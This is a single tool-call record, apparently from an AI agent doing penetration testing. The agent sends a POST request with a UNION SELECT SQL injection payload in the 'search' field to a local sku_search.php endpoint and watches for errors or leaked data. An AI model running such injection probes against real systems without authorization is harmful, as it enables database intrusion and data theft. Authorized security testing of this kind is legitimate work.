# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 执行UNION SELECT注入测试完成最后一个验证点

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否触发UNION错误或回显异常数据","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"search=test' UNION SELECT NULL,NULL-- -","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_search.php"},"human_readable_thought":"执行UNION SELECT注入测试完成最后一个验证点","identifier":"sqli_union_test","next_movements":[{"id":"sqli_union_test","op":"doing"}]}
```

